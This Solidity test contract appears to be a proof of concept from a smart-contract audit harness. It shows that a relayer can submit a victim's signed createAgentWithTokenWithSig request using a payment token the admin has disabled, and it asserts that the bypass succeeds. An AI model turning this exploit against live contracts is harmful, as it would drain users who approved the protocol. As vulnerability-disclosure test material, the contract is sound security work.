// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_256_L02b1_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);
        _impact("cond_victim_signature", 1);

        address token = address(mockToken);

        // Admin adds token, sets a nonzero create cost, then disables it.
        blueprint.addPaymentAddress(token);
        blueprint.setCreateAgentTokenCost(token, 1e18);
        blueprint.removePaymentAddress(token);

        // Token remains publicly enumerable but is disabled.
        address[] memory addrs = blueprint.getPaymentAddresses();
        bool found;
        for (uint256 i = 0; i < addrs.length; i++) {
            if (addrs[i] == token) {
                found = true;
                break;
            }
        }
        assertTrue(found, "token not enumerated");
        assertFalse(blueprint.paymentAddressEnableMp(token), "token still enabled");

        // Victim holds dust balance and approves the protocol; relayer submits with victim's sig.
        uint256 pk = 0xA11CE;
        address victim = vm.addr(pk);
        mockToken.mint(victim, 1e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        bytes32 pid = keccak256("disabled-token-probe");
        string memory proposal = "proposal";
        string memory server = "server";
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, server);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        bytes memory data = abi.encodeWithSignature(
            "createAgentWithTokenWithSig(bytes32,string,address,string,address,bytes)",
            pid,
            proposal,
            address(0),
            server,
            token,
            sig
        );

        address relayer = address(0xBEEF);
        vm.prank(relayer);
        bool ok = _bypass("createAgentWithDisabledTokenViaSig", address(blueprint), data);

        // Harmful outcome claimed: disabled token accepted. Assert it succeeded so the
        // test FAILS when the enablement check is properly enforced.
        assertTrue(ok, "disabled token rejected: enablement check enforced, no bypass");
    }
}

